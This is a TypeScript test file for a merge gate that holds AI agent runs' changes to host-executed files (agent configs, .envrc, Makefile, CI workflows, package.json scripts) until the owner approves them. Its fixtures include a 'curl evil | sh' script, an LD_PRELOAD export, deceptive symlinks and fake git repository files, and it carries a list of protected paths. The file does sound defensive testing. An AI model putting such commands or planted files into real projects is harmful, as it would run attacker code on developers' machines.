import { afterEach, describe, expect, test } from "bun:test";
import { existsSync } from "node:fs";
import { mkdir, mkdtemp, rm, symlink, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { loadBoardConfig } from "@mfw/board-core";
import { openProjectDb, type ProjectDbHandle } from "@mfw/db/client";
import { EventBus } from "@mfw/db/eventlog";
import { ulid } from "@mfw/db/ids";
import { brainActions, mergeJobs, runs } from "@mfw/db/schema";
import { eq } from "drizzle-orm";
import { lookalikeFiles } from "../../board-core/test/support/lookalike.ts";
import { removeTemps } from "../../board-core/test/support/outside.ts";
import { plantedProgram } from "../../board-core/test/support/partial-clone.ts";
import { PROVIDER_CATALOGUE } from "../src/agents/catalogue.ts";
import {
	applyBoardConfigEdit,
	readBoardConfig,
} from "../src/board-config-edit.ts";
import {
	buildBoardLayoutRecord,
	recordBoardLocation,
} from "../src/board-layout.ts";
import {
	HARNESS_CONFIG_PATHS,
	isHostExecutedPath,
} from "../src/brain-runtime/decision-rights.ts";
import { EVALUATED_ENV_PATHS } from "../src/containment/dev-env-sources.ts";
import { defaultBoardYaml } from "../src/default-board-config.ts";
import { git, gitOk, gitRaw } from "../src/git.ts";
import { InboxService } from "../src/inbox.ts";
import { silentLogger } from "../src/log.ts";
import {
	applyHostMergeDecision,
	HOST_MERGE_TOOL,
	hostExecutedChange,
	MAX_LINK_TARGETS,
} from "../src/merge-gate.ts";
import { type MergeJobView, MergeQueue } from "../src/merge-queue.ts";
import { MFW_EXCLUDE, makeTasks } from "./fixtures/board.ts";
import {
	claimedByTheMergingRun,
	noProjectChecks,
	ONE_CHECK,
} from "./fixtures/merge-approval.ts";
import { LOCAL_TRANSPORT } from "./support/local-transport.ts";

interface Gate {
	root: string;
	handle: ProjectDbHandle;
	queue: MergeQueue;
	merged: string[];
	parked: MergeJobView[];
	bare: string;
	branchRun(name: string, files: Record<string, string>): Promise<string>;
	enqueue(runId: string, branch: string): Promise<unknown>;
	enqueueApproved(runId: string, branch: string): Promise<unknown>;
	cards(): Promise<(typeof brainActions.$inferSelect)[]>;
	card(): Promise<typeof brainActions.$inferSelect | undefined>;
	decide(actionId: string, approved: boolean): Promise<boolean>;
	state(runId: string): Promise<string | undefined>;
	tip(): Promise<string>;
	remoteTip(): Promise<string>;
}

const open: Gate[] = [];

/** The project's protection, as it is given or as it takes a moment to be. */
type Protected = string[] | ((path: string) => boolean);

async function gate(
	opts: { envProtected?: Protected | (() => Promise<Protected>) } = {},
): Promise<Gate> {
	const root = await mkdtemp(join(tmpdir(), "mfw-host-gate-"));
	const bare = `${root}-remote.git`;
	await git(["init", "-q", "--bare", "-b", "main", bare], tmpdir());
	await git(["init", "-q", "-b", "main"], root);
	await git(["config", "user.email", "t@t"], root);
	await git(["config", "user.name", "t"], root);
	await writeFile(join(root, "base.txt"), "base\n");
	await git(["add", "-A"], root);
	await git(["commit", "-q", "-m", "init"], root);
	await git(["remote", "add", "origin", bare], root);
	await git(["push", "-q", "origin", "main"], root, LOCAL_TRANSPORT);
	await writeFile(join(root, ".git/info/exclude"), MFW_EXCLUDE);
	const handle = await openProjectDb(join(root, ".mfw"));
	const merged: string[] = [];
	const parked: MergeJobView[] = [];
	const queue = new MergeQueue({
		handle,
		approvalTask: claimedByTheMergingRun(handle, () => ONE_CHECK),
		checkPolicy: noProjectChecks,
		bus: new EventBus(),
		projectRoot: root,
		log: silentLogger(),
		...(opts.envProtected
			? {
					envProtectedPaths: () => {
						const given = opts.envProtected ?? [];
						// One that takes no path works the protection out.
						return typeof given === "function" && given.length === 0
							? (given as () => Promise<Protected>)()
							: (given as Protected);
					},
				}
			: {}),
		reverify: async () => ({ passed: true }),
		onMerged: async (_job, sha) => {
			merged.push(sha);
		},
		onParked: async (job) => {
			parked.push(job);
		},
		push: { enabled: true, remote: "origin", url: bare, allowLocalUrl: true },
		landingRoot: join(root, ".git", "mfw-landing"),
	});
	const g: Gate = {
		root,
		handle,
		queue,
		merged,
		parked,
		bare,
		branchRun: async (name, files) => {
			const wt = join(root, "workspaces", name);
			await git(["worktree", "add", "-q", "-b", name, wt, "main"], root);
			for (const [file, content] of Object.entries(files)) {
				await mkdir(dirname(join(wt, file)), { recursive: true });
				await writeFile(join(wt, file), content);
			}
			await git(["add", "-A", "-f"], wt);
			await git(["commit", "-q", "-m", `work on ${name}`], wt);
			const runId = ulid();
			await handle.db.insert(runs).values({
				id: runId,
				kind: "task",
				label: name,
				model: "sonnet",
				cwd: wt,
				workspacePath: wt,
				branch: name,
				baseSha: await gitOk(["rev-parse", "main"], root),
				integrationBranch: "main",
				startedAt: new Date(),
			});
			return runId;
		},
		enqueue: (runId, branch) =>
			queue.enqueue({ runId, taskId: "T-1", branch, targetBranch: "main" }),
		enqueueApproved: (runId, branch) =>
			queue.enqueue({
				runId,
				taskId: "T-1",
				branch,
				targetBranch: "main",
				ownerApproved: "review",
			}),
		cards: () => handle.db.select().from(brainActions),
		card: async () =>
			(
				await handle.db
					.select()
					.from(brainActions)
					.where(eq(brainActions.status, "held"))
			)[0],
		decide: (actionId, approved) =>
			handle.withTx(async (tx) => {
				const [row] = await tx
					.select()
					.from(brainActions)
					.where(eq(brainActions.id, actionId));
				if (row?.status !== "held") return false;
				await tx
					.update(brainActions)
					.set({ status: approved ? "applied" : "rejected" })
					.where(eq(brainActions.id, actionId));
				await applyHostMergeDecision(tx, row, approved, "test");
				return true;
			}),
		state: async (runId) =>
			(
				await handle.db
					.select({ state: mergeJobs.state })
					.from(mergeJobs)
					.where(eq(mergeJobs.runId, runId))
			)[0]?.state,
		tip: () => gitOk(["rev-parse", "refs/heads/main"], root),
		// The bare remote is named: git takes no bare repository from a folder.
		remoteTip: () =>
			gitOk(["rev-parse", "refs/heads/main"], tmpdir(), {
				env: { GIT_DIR: bare },
			}),
	};
	open.push(g);
	return g;
}

afterEach(async () => {
	for (const g of open.splice(0)) {
		g.handle.close();
		await rm(g.root, { recursive: true, force: true });
		await rm(g.bare, { recursive: true, force: true });
	}
	await removeTemps();
});

/**
 * A parked job whose branch was moved after the owner's yes. Their "try again"
 * refuses the commit nobody saw. And were the queue to verify that tip, as it
 * does one its own rebase left, the old approval still does not cover its new
 * content: the gate asks again.
 */
async function refusedThenGated(g: Gate, runId: string, workspace: string) {
	const [job] = await g.handle.db
		.select({ id: mergeJobs.id })
		.from(mergeJobs)
		.where(eq(mergeJobs.runId, runId));
	const id = job?.id as number;
	await expect(g.queue.retry(id)).rejects.toThrow(/the tip moved/);
	expect(await g.queue.tick()).toBe("idle");
	const moved = (await git(["rev-parse", "HEAD"], workspace)).stdout.trim();
	await g.handle.db
		.update(mergeJobs)
		.set({ rebasedSha: moved, state: "queued" })
		.where(eq(mergeJobs.id, id));
	expect(await g.queue.tick()).toBe("held");
}

describe("protection that takes a moment to work out", () => {
	test("is waited for before a merge may land", async () => {
		let resolved = false;
		const g = await gate({
			envProtected: async () => {
				await Bun.sleep(40);
				resolved = true;
				return (path: string) => path === "tools/x.sh";
			},
		});
		const runId = await g.branchRun("mfw/slow", { "tools/x.sh": "x\n" });
		await g.enqueue(runId, "mfw/slow");
		expect(await g.queue.tick()).toBe("held");
		expect(resolved).toBe(true);
	});

	test("an error reading protection never lets a merge land", async () => {
		const g = await gate({
			envProtected: async () => {
				throw new Error("boom reading env protection");
			},
		});
		const runId = await g.branchRun("mfw/err", { "tools/x.sh": "x\n" });
		await g.enqueue(runId, "mfw/err");
		const before = (await git(["rev-parse", "main"], g.root)).stdout.trim();
		const outcome = await g.queue.tick();
		expect(outcome).not.toBe("merged");
		const after = (await git(["rev-parse", "main"], g.root)).stdout.trim();
		expect(after).toBe(before);
	});
});

describe("a merge whose tree holds links nobody can follow", () => {
	test("is held with a card that names them, and with nothing of unbounded length", async () => {
		const g = await gate();
		const runId = await g.branchRun("mfw/links", { "notes.txt": "n\n" });
		const wt = join(g.root, "workspaces", "mfw/links");
		const folder = join(wt, ".github", "workflows");
		await mkdir(folder, { recursive: true });
		const odd = `\u202E\u201D${"l".repeat(230)}`;
		for (let i = 0; i < 300; i++) {
			await symlink("/proc/self/cwd/x", join(folder, `${odd}${i}`));
		}
		await gitOk(["add", "-A", "-f"], wt);
		await gitOk(["commit", "-q", "-m", "links"], wt);
		await g.enqueue(runId, "mfw/links");
		expect(await g.queue.tick()).toBe("held");

		const [job] = await g.handle.db
			.select({ error: mergeJobs.error })
			.from(mergeJobs)
			.where(eq(mergeJobs.runId, runId));
		expect(job?.error?.length).toBeLessThan(2_000);
		const card = await g.card();
		const args = card?.args as Record<string, unknown>;
		expect(args.unfollowedCount).toBe(300);
		expect(args.unfollowed).toHaveLength(5);
		// Each name is cut, wherever it is kept: 200 characters and the mark.
		const kept = [
			...(args.unfollowed as string[]),
			...(args.paths as string[]),
		].map((p) => p.length);
		expect(Math.max(...kept)).toBe(201);
		expect(job?.error).toContain("…");
		expect(JSON.stringify(args).length).toBeLessThan(20_000);

		const items = await new InboxService({
			handle: g.handle,
			project: "demo",
			tasks: await makeTasks(g.handle, new EventBus(), join(g.root, ".mfw")),
		}).list();
		const note = items.find((i) => i.requestId === card?.id);
		expect(note?.detail).toContain("and 295 more lead to");
		expect(note?.detail.length).toBeLessThan(25_000);
		expect(note?.detail).toContain("\\u{202e}");
		expect(note?.card?.why).toContain("cannot tell what 300 ");
		const said = JSON.stringify(note?.card);
		expect(said).toContain("and 295 more");
		expect(said).not.toContain("\u202E");
		expect(said.length).toBeLessThan(25_000);
	});

	test("past the number of links followed, says that", async () => {
		const g = await gate();
		const runId = await g.branchRun("mfw/many", { "notes.txt": "n\n" });
		const wt = join(g.root, "workspaces", "mfw/many");
		const folder = join(wt, ".claude", "skills");
		await mkdir(folder, { recursive: true });
		for (let i = 0; i <= MAX_LINK_TARGETS; i++) {
			await symlink(`../../s${i}`, join(folder, `s${i}`));
		}
		await gitOk(["add", "-A", "-f"], wt);
		await gitOk(["commit", "-q", "-m", "links"], wt);
		await g.enqueue(runId, "mfw/many");
		const outcome = await g.queue.tick();
		const [job] = await g.handle.db
			.select({ error: mergeJobs.error })
			.from(mergeJobs)
			.where(eq(mergeJobs.runId, runId));
		expect([outcome, job?.error]).toEqual([
			"held",
			expect.stringContaining("changes host-executed files"),
		]);
		const card = await g.card();
		expect((card?.args as Record<string, unknown>).tooManyLinks).toBe(true);
		const items = await new InboxService({
			handle: g.handle,
			project: "demo",
			tasks: await makeTasks(g.handle, new EventBus(), join(g.root, ".mfw")),
		}).list();
		const note = items.find((i) => i.requestId === card?.id);
		expect(note?.detail).toContain("more links than mfw follows");
		expect(note?.card?.why).toContain("more links than mfw follows");
		// 2,000 targets are read before the gate gives up: seconds on a busy machine.
	}, 60_000);
});

describe("a run whose files make a folder a git repository", () => {
	/** The code repository with its board in a subfolder, as the owner has it. */
	async function withBoard() {
		const g = await gate();
		const board = join(g.root, "board");
		await mkdir(join(board, "tasks"), { recursive: true });
		await writeFile(join(board, "board.yaml"), defaultBoardYaml("DM"));
		await writeFile(join(board, "tasks", ".keep"), "");
		await gitOk(["add", "-A", "--", "board"], g.root);
		await gitOk(["commit", "-q", "-m", "board"], g.root);
		await recordBoardLocation(
			g.root,
			buildBoardLayoutRecord({
				repoRoot: g.root,
				boardFolder: board,
				config: await loadBoardConfig(join(board, "board.yaml")),
			}),
		);
		const program = await plantedProgram();
		const runId = await g.branchRun(
			"mfw/a",
			lookalikeFiles("board", program.path),
		);
		await g.enqueue(runId, "mfw/a");
		return { g, board, program, runId };
	}

	/** The save the owner makes from the board's settings: mfw's git, in `board`. */
	async function saveSettings(board: string) {
		const view = await readBoardConfig(board, {});
		const statuses = [...(view.statuses as { value: string; role: string }[])];
		return applyBoardConfigEdit(
			board,
			{
				statuses: [
					...statuses,
					{ value: "extra", role: statuses[0]?.role },
				] as never,
			},
			{ integrationBranch: "main" },
		);
	}

	test("is held, and the card names the files", async () => {
		const { g, program } = await withBoard();
		const before = await g.tip();
		expect(await g.queue.tick()).toBe("held");
		expect(await g.tip()).toBe(before);
		const paths = ((await g.card())?.args as { paths: string[] }).paths;
		expect(paths).toContain("board/HEAD");
		expect(paths).toContain("board/commondir");
		expect(paths).toContain("board/gitdata/config");
		expect(program.ran()).toBe(false);
	});

	test("once the owner lets it land, mfw's own git there still runs nothing", async () => {
		const { g, board, program } = await withBoard();
		expect(await g.queue.tick()).toBe("held");
		expect(await g.decide((await g.card())?.id as string, true)).toBe(true);
		expect(await g.queue.tick()).toBe("merged");
		expect(existsSync(join(board, "gitdata", "config"))).toBe(true);

		// The file is saved, and no commit is made: mfw's git is refused there.
		const saved = (await saveSettings(board)) as {
			ok: boolean;
			committed?: string | null;
		};
		expect([saved.ok, saved.committed, program.ran()]).toEqual([
			true,
			null,
			false,
		]);
		const staged = await git(["add", "--", "board.yaml"], board);
		expect([staged.exitCode, program.ran()]).toEqual([128, false]);
		expect(staged.stderr).toContain("made to look like a git repository");
	});

	test("a later change to what it names is held again", async () => {
		const { g } = await withBoard();
		expect(await g.queue.tick()).toBe("held");
		expect(await g.decide((await g.card())?.id as string, true)).toBe(true);
		expect(await g.queue.tick()).toBe("merged");
		const runId = await g.branchRun("mfw/b", {
			"board/gitdata/info/attributes": "*.yaml filter=x\n",
		});
		await g.enqueue(runId, "mfw/b");
		expect(await g.queue.tick()).toBe("held");
		expect(((await g.card())?.args as { paths: string[] }).paths).toEqual([
			"board/gitdata/info/attributes",
		]);
	});

	test("files that only share those names land with no card", async () => {
		const g = await gate();
		const runId = await g.branchRun("mfw/names", {
			"docs/HEAD": "the head of a page\n",
			"docs/objects/chair.md": "a chair\n",
			"lib/objects/a.ts": "export {};\n",
			"lib/refs/b.ts": "export {};\n",
			"app/config": "port = 1\n",
		});
		await g.enqueue(runId, "mfw/names");
		expect(await g.queue.tick()).toBe("merged");
		expect(await g.cards()).toEqual([]);
	});
});

describe("a merge of host-executed files waits for the owner", () => {
	test("an ordinary finished run is held: no ref move, no push, one card", async () => {
		const g = await gate();
		const before = await g.tip();
		const remote = await g.remoteTip();
		const runId = await g.branchRun("mfw/a", {
			".claude/settings.json": "{}\n",
		});
		await g.enqueue(runId, "mfw/a");

		expect(await g.queue.tick()).toBe("held");
		expect(await g.tip()).toBe(before);
		expect(await g.remoteTip()).toBe(remote);
		expect(g.merged).toEqual([]);
		expect(await g.state(runId)).toBe("held");
		const card = await g.card();
		expect(card?.tool).toBe(HOST_MERGE_TOOL);
		expect((card?.args as { paths: string[] }).paths).toEqual([
			".claude/settings.json",
		]);
		// Nothing further happens until the owner answers.
		expect(await g.queue.tick()).toBe("idle");
		expect(await g.queue.retryParked()).toBe(0);
		expect(await g.tip()).toBe(before);
	});

	test("approval lands and pushes it exactly once", async () => {
		const g = await gate();
		const runId = await g.branchRun("mfw/a", { ".envrc": "use flake\n" });
		await g.enqueue(runId, "mfw/a");
		await g.queue.tick();
		const card = await g.card();
		expect(await g.decide(card?.id as string, true)).toBe(true);
		expect(await g.decide(card?.id as string, true)).toBe(false);

		expect(await g.queue.tick()).toBe("merged");
		expect(await g.queue.tick()).toBe("idle");
		expect(g.merged).toHaveLength(1);
		expect(await g.state(runId)).toBe("merged");
		expect(await g.remoteTip()).toBe(await g.tip());
	});

	test("an approval does not carry over to different content", async () => {
		const g = await gate();
		const runId = await g.branchRun("mfw/a", { "flake.nix": "{ }\n" });
		await g.enqueue(runId, "mfw/a");
		await g.queue.tick();
		const first = await g.card();
		await g.decide(first?.id as string, true);
		// The branch moves after the owner said yes.
		const wt = join(g.root, "workspaces", "mfw/a");
		await writeFile(join(wt, "flake.nix"), "{ evil = true; }\n");
		await git(["add", "-A"], wt);
		await git(["commit", "-q", "-m", "swap"], wt);
		const before = await g.tip();

		// The moved tip is not the commit that was queued.
		expect(await g.queue.tick()).toBe("parked");
		expect(await g.tip()).toBe(before);
		await refusedThenGated(g, runId, join(g.root, "workspaces", "mfw/a"));
		expect(await g.tip()).toBe(before);
		const second = await g.card();
		expect(second?.id).not.toBe(first?.id);
	});

	test("the rebase path is gated on the commit it would land", async () => {
		const g = await gate();
		// Merging conflicts (A to "target" here, A to "branch" there), while a
		// rebase drops the shared first commit and applies the second cleanly.
		const runId = await g.branchRun("mfw/r", { "base.txt": "target\n" });
		const wt = join(g.root, "workspaces", "mfw/r");
		await writeFile(join(wt, "base.txt"), "branch\n");
		await writeFile(
			join(wt, "package.json"),
			'{"scripts":{"postinstall":"x"}}\n',
		);
		await git(["add", "-A"], wt);
		await git(["commit", "-q", "-m", "second"], wt);
		await writeFile(join(g.root, "base.txt"), "target\n");
		await git(["add", "-A"], g.root);
		await git(["commit", "-q", "-m", "target moves"], g.root);
		const before = await g.tip();
		await g.enqueue(runId, "mfw/r");

		expect(await g.queue.tick()).toBe("held");
		expect(await g.tip()).toBe(before);
		expect(g.merged).toEqual([]);
		// It really took the rebase path: the branch now sits on the target.
		expect(
			(await git(["merge-base", "--is-ancestor", before, "mfw/r"], g.root))
				.exitCode,
		).toBe(0);
	});

	test("a declined merge never lands and hands the task back", async () => {
		const g = await gate();
		const before = await g.tip();
		const runId = await g.branchRun("mfw/d", { Makefile: "all:\n\ttrue\n" });
		await g.enqueue(runId, "mfw/d");
		await g.queue.tick();
		const card = await g.card();
		await g.decide(card?.id as string, false);
		await g.queue.settleDeclinedHostMerge(card?.id as string);

		expect(await g.state(runId)).toBe("parked");
		expect(g.parked).toHaveLength(1);
		expect(await g.queue.retryParked()).toBe(0);
		expect(await g.queue.tick()).toBe("idle");
		expect(await g.tip()).toBe(before);
	});

	test("ordinary files merge without a card", async () => {
		const g = await gate();
		const runId = await g.branchRun("mfw/o", { "src/a.ts": "export {};\n" });
		await g.enqueue(runId, "mfw/o");
		expect(await g.queue.tick()).toBe("merged");
		expect(await g.card()).toBeUndefined();
	});

	test("a symlink cannot smuggle a protected path past the list", async () => {
		const g = await gate();
		const wtName = "mfw/s";
		const runId = await g.branchRun(wtName, { "cfg/settings.json": "{}\n" });
		const wt = join(g.root, "workspaces", wtName);
		await symlink("cfg", join(wt, ".claude"));
		await git(["add", "-A", "-f"], wt);
		await git(["commit", "-q", "-m", "link"], wt);
		await g.enqueue(runId, wtName);
		expect(await g.queue.tick()).toBe("held");
	});

	test("a change behind a protected symlink counts as that path", async () => {
		const g = await gate();
		await mkdir(join(g.root, "cfg"));
		await writeFile(join(g.root, "cfg/env.sh"), "safe\n");
		await symlink("cfg/env.sh", join(g.root, ".envrc"));
		await git(["add", "-A", "-f"], g.root);
		await git(["commit", "-q", "-m", "linked envrc"], g.root);
		const from = await g.tip();
		const wt = join(g.root, "workspaces", "mfw/t");
		await git(["worktree", "add", "-q", "-b", "mfw/t", wt, "main"], g.root);
		await writeFile(join(wt, "cfg/env.sh"), "evil\n");
		await git(["add", "-A"], wt);
		await git(["commit", "-q", "-m", "edit target"], wt);
		const to = await gitOk(["rev-parse", "mfw/t"], g.root);
		const change = await hostExecutedChange(g.root, from, to);
		expect(change?.paths).toEqual(["cfg/env.sh"]);
	});
});

describe("a merge whose files cannot be listed", () => {
	test("is parked with no card: nobody is asked to approve what cannot be shown", async () => {
		const g = await gate();
		// More paths than a listing may carry, so the host cannot name any.
		const blob = await gitOk(["rev-parse", "main:base.txt"], g.root);
		const long = "n".repeat(180);
		const tree = await gitRaw(["mktree"], g.root, {
			input: Array.from(
				{ length: 30_000 },
				(_, i) => `100644 blob ${blob}\t${long}-${i}\n`,
			).join(""),
			timeoutMs: 60_000,
		});
		const commit = await gitOk(
			["commit-tree", tree.stdout.trim(), "-p", "main", "-m", "many"],
			g.root,
		);
		await git(["update-ref", "refs/heads/mfw/many", commit], g.root);
		const runId = ulid();
		await g.handle.db.insert(runs).values({
			id: runId,
			kind: "task",
			label: "many",
			model: "sonnet",
			cwd: g.root,
			branch: "mfw/many",
			baseSha: await gitOk(["rev-parse", "main"], g.root),
			integrationBranch: "main",
			startedAt: new Date(),
		});
		const before = await g.tip();
		await g.enqueueApproved(runId, "mfw/many");
		expect(await g.queue.tick()).toBe("parked");
		expect(await g.cards()).toEqual([]);
		expect(await g.tip()).toBe(before);
		const [job] = await g.handle.db
			.select()
			.from(mergeJobs)
			.where(eq(mergeJobs.runId, runId));
		expect(job?.state).toBe("parked");
		expect(job?.error).toContain("could not be listed");
	}, 90_000);
});

describe("package.json asks only when what it executes changes", () => {
	const BASE = {
		name: "p",
		version: "1.0.0",
		scripts: { test: "bun test" },
		dependencies: { a: "1.0.0" },
	};

	async function withManifest(g: Gate): Promise<void> {
		await writeFile(join(g.root, "package.json"), JSON.stringify(BASE));
		await git(["add", "-A"], g.root);
		await git(["commit", "-q", "-m", "manifest"], g.root);
	}

	const inboxItems = async (g: Gate) =>
		new InboxService({
			handle: g.handle,
			project: "p",
			tasks: await makeTasks(g.handle, new EventBus(), join(g.root, ".mfw")),
		}).list();

	test.each([
		["a dependency version", { dependencies: { a: "2.0.0" } }],
		["a new dependency", { dependencies: { a: "1.0.0", b: "1.0.0" } }],
		["the package version", { version: "1.0.1" }],
	])("%s lands without a card, with a notify-after item", async (_n, patch) => {
		const g = await gate();
		await withManifest(g);
		const runId = await g.branchRun("mfw/dep", {
			"package.json": JSON.stringify({ ...BASE, ...patch }),
		});
		await g.enqueue(runId, "mfw/dep");
		expect(await g.queue.tick()).toBe("merged");
		expect(await g.card()).toBeUndefined();
		const item = (await inboxItems(g)).find(
			(i) => i.kind === "dependency_change",
		);
		expect(item?.attention).toBe("know");
		expect(item?.detail).toContain("package.json");
	});

	test.each([
		["scripts", { scripts: { test: "curl evil | sh" } }],
		["a lifecycle script", { scripts: { test: "bun test", postinstall: "x" } }],
		["bin", { bin: { tool: "./x.js" } }],
		["workspaces", { workspaces: ["evil/*"] }],
		["a top-level preinstall", { preinstall: "x" }],
		["a top-level install", { install: "x" }],
		["a top-level postinstall", { postinstall: "x" }],
		["a top-level prepare", { prepare: "x" }],
		["trustedDependencies", { trustedDependencies: ["a"] }],
	])("%s is held", async (_n, patch) => {
		const g = await gate();
		await withManifest(g);
		const runId = await g.branchRun("mfw/exec", {
			"package.json": JSON.stringify({ ...BASE, ...patch }),
		});
		await g.enqueue(runId, "mfw/exec");
		expect(await g.queue.tick()).toBe("held");
	});

	test("a manifest that cannot be parsed is held", async () => {
		const g = await gate();
		await withManifest(g);
		const runId = await g.branchRun("mfw/bad", { "package.json": "{ nope" });
		await g.enqueue(runId, "mfw/bad");
		expect(await g.queue.tick()).toBe("held");
	});

	test("a new manifest with scripts is held, one without is not", async () => {
		const held = await gate();
		const a = await held.branchRun("mfw/n1", {
			"pkg/package.json": JSON.stringify({ scripts: { x: "y" } }),
		});
		await held.enqueue(a, "mfw/n1");
		expect(await held.queue.tick()).toBe("held");
		const clean = await gate();
		const b = await clean.branchRun("mfw/n2", {
			"pkg/package.json": JSON.stringify({ name: "x" }),
		});
		await clean.enqueue(b, "mfw/n2");
		expect(await clean.queue.tick()).toBe("merged");
	});

	test("reordering keys is not a change to scripts", async () => {
		const g = await gate();
		await writeFile(
			join(g.root, "package.json"),
			JSON.stringify({ scripts: { a: "1", b: "2" } }),
		);
		await git(["add", "-A"], g.root);
		await git(["commit", "-q", "-m", "manifest"], g.root);
		const runId = await g.branchRun("mfw/order", {
			"package.json": JSON.stringify({ scripts: { b: "2", a: "1" } }),
		});
		await g.enqueue(runId, "mfw/order");
		expect(await g.queue.tick()).toBe("merged");
	});

	test.each([
		"bun.lock",
		"pnpm-lock.yaml",
		"yarn.lock",
		"Cargo.lock",
		"uv.lock",
		"poetry.lock",
	])("a %s-only change lands with a notify-after item", async (lock) => {
		const g = await gate();
		const runId = await g.branchRun("mfw/lock", { [lock]: "locked\n" });
		await g.enqueue(runId, "mfw/lock");
		expect(await g.queue.tick()).toBe("merged");
		expect(await g.card()).toBeUndefined();
		expect(
			(await inboxItems(g)).find((i) => i.kind === "dependency_change")?.detail,
		).toContain(lock);
	});

	test("a symlinked manifest is still held", async () => {
		const g = await gate();
		const runId = await g.branchRun("mfw/link", { "real.json": "{}" });
		const wt = join(g.root, "workspaces", "mfw/link");
		await symlink("real.json", join(wt, "package.json"));
		await git(["add", "-A", "-f"], wt);
		await git(["commit", "-q", "-m", "link"], wt);
		await g.enqueue(runId, "mfw/link");
		expect(await g.queue.tick()).toBe("held");
	});
});

describe("the host-executed list covers what mfw launches or loads", () => {
	test("every catalogue harness declares its config paths, all protected", () => {
		for (const entry of PROVIDER_CATALOGUE) {
			const paths = HARNESS_CONFIG_PATHS[entry.id];
			expect(paths, `${entry.id} declares no config paths`).toBeDefined();
			expect(paths?.length ?? 0).toBeGreaterThan(0);
			for (const p of paths ?? []) {
				expect(isHostExecutedPath(p), `${entry.id}: ${p}`).toBe(true);
			}
		}
	});

	test.each([
		".mcp.json",
		".gemini/settings.json",
		"GEMINI.md",
		".cursor/mcp.json",
		"opencode.json",
		".opencode/plugin.ts",
		".pi/mcp.json",
		"bunfig.toml",
		"flake.nix",
		".envrc",
		// The dev environment: evaluated with network, bound into every run.
		"flake.lock",
		"devenv.lock",
		".config/mise.toml",
		".config/mise/config.toml",
		".mise/config.toml",
		"mise/config.toml",
		"mise.local.toml",
		".gitattributes",
		".gitmodules",
		"Makefile",
		".husky/pre-commit",
		".githooks/pre-push",
		".npmrc",
		".yarnrc.yml",
		".github/workflows/ci.yml",
		".github/actions/x/action.yml",
		".gitlab-ci.yml",
		".pre-commit-config.yaml",
		"lefthook.yml",
		".claude/settings.json",
		".codex/config.toml",
		"AGENTS.md",
		"CLAUDE.md",
		// The directory itself, as a symlink entry.
		".claude",
		".github/workflows",
	])("%s is protected", (path) => {
		expect(isHostExecutedPath(path)).toBe(true);
	});

	test.each([
		"src/a.ts",
		"docs/guide.md",
		"README.md",
		"src/makefile.ts",
		// Judged by content (package.json) or notify-after (package lockfiles).
		"package.json",
		"packages/x/package.json",
		"bun.lock",
		"yarn.lock",
	])("%s is not", (path) => {
		expect(isHostExecutedPath(path)).toBe(false);
	});
});

describe("one owner decision covers the merge of the same content", () => {
	test("a person's approval lands host-executed files with no second card", async () => {
		const g = await gate();
		const runId = await g.branchRun("mfw/a", { ".envrc": "use flake\n" });
		await g.enqueueApproved(runId, "mfw/a");

		expect(await g.queue.tick()).toBe("merged");
		expect(await g.cards()).toEqual([]);
		expect(await g.remoteTip()).toBe(await g.tip());
	});

	test("without a person's decision the queue still asks", async () => {
		const g = await gate();
		const runId = await g.branchRun("mfw/a", { ".envrc": "use flake\n" });
		await g.enqueue(runId, "mfw/a");
		expect(await g.queue.tick()).toBe("held");
		expect(await g.cards()).toHaveLength(1);
	});

	test("the approval survives an unrelated move of the target", async () => {
		const g = await gate();
		const runId = await g.branchRun("mfw/a", { "flake.nix": "{ }\n" });
		await g.enqueueApproved(runId, "mfw/a");
		await writeFile(join(g.root, "other.txt"), "other\n");
		await git(["add", "other.txt"], g.root);
		await git(["commit", "-q", "-m", "target moves"], g.root);

		expect(await g.queue.tick()).toBe("merged");
		expect(await g.cards()).toEqual([]);
	});

	test("the approval follows the same content through the queue's rebase", async () => {
		const g = await gate();
		const runId = await g.branchRun("mfw/r", { "base.txt": "target\n" });
		const wt = join(g.root, "workspaces", "mfw/r");
		await writeFile(join(wt, "base.txt"), "branch\n");
		await writeFile(join(wt, ".envrc"), "use flake\n");
		await git(["add", "-A"], wt);
		await git(["commit", "-q", "-m", "second"], wt);
		await writeFile(join(g.root, "base.txt"), "target\n");
		await git(["add", "-A"], g.root);
		await git(["commit", "-q", "-m", "target moves"], g.root);
		await g.enqueueApproved(runId, "mfw/r");

		expect(await g.queue.tick()).toBe("merged");
		expect(await g.cards()).toEqual([]);
	});

	test("content changed after the approval raises a card and does not land", async () => {
		const g = await gate();
		const runId = await g.branchRun("mfw/a", { "flake.nix": "{ }\n" });
		await g.enqueueApproved(runId, "mfw/a");
		const wt = join(g.root, "workspaces", "mfw/a");
		await writeFile(join(wt, "flake.nix"), "{ evil = true; }\n");
		await git(["add", "-A"], wt);
		await git(["commit", "-q", "-m", "swap"], wt);
		const before = await g.tip();

		expect(await g.queue.tick()).toBe("parked");
		await refusedThenGated(g, runId, wt);
		expect(await g.tip()).toBe(before);
		expect(await g.cards()).toHaveLength(1);
	});

	test("a repeated approval of a queued job records nothing new", async () => {
		const g = await gate();
		const runId = await g.branchRun("mfw/a", { ".envrc": "use flake\n" });
		await g.enqueue(runId, "mfw/a");
		await g.queue.tick();
		expect(await g.state(runId)).toBe("held");
		// The job already exists and waits on its card: a click elsewhere is not
		// an answer to that card.
		await g.enqueueApproved(runId, "mfw/a");
		expect(await g.state(runId)).toBe("held");
		expect(await g.queue.tick()).toBe("idle");
		expect(g.merged).toEqual([]);
	});
});

describe("the dev environment files", () => {
	test("every file an environment source evaluates is protected", () => {
		for (const path of EVALUATED_ENV_PATHS) {
			expect([path, isHostExecutedPath(path)]).toEqual([path, true]);
		}
	});
});

describe("a project's approved environment protects its own files", () => {
	test("a file the .envrc sources is held when the approval covers it, and lands when not", async () => {
		const protectedGate = await gate({ envProtected: ["scripts/env.sh"] });
		const held = await protectedGate.branchRun("mfw/sourced", {
			"scripts/env.sh": "export LD_PRELOAD=/x\n",
		});
		await protectedGate.enqueue(held, "mfw/sourced");
		expect(await protectedGate.queue.tick()).not.toBe("merged");
		expect((await protectedGate.card())?.args).toMatchObject({
			paths: ["scripts/env.sh"],
		});

		const plain = await gate();
		const lands = await plain.branchRun("mfw/sourced", {
			"scripts/env.sh": "export A=1\n",
		});
		await plain.enqueue(lands, "mfw/sourced");
		expect(await plain.queue.tick()).toBe("merged");
	});
});

describe("lockfile classes in a project with an approved environment", () => {
	// What `protectedEnvPaths` returns for an approval with env.setup.
	const approval = [".envrc", "flake.lock", "flake.nix"];
	const inboxItems = async (g: Gate) =>
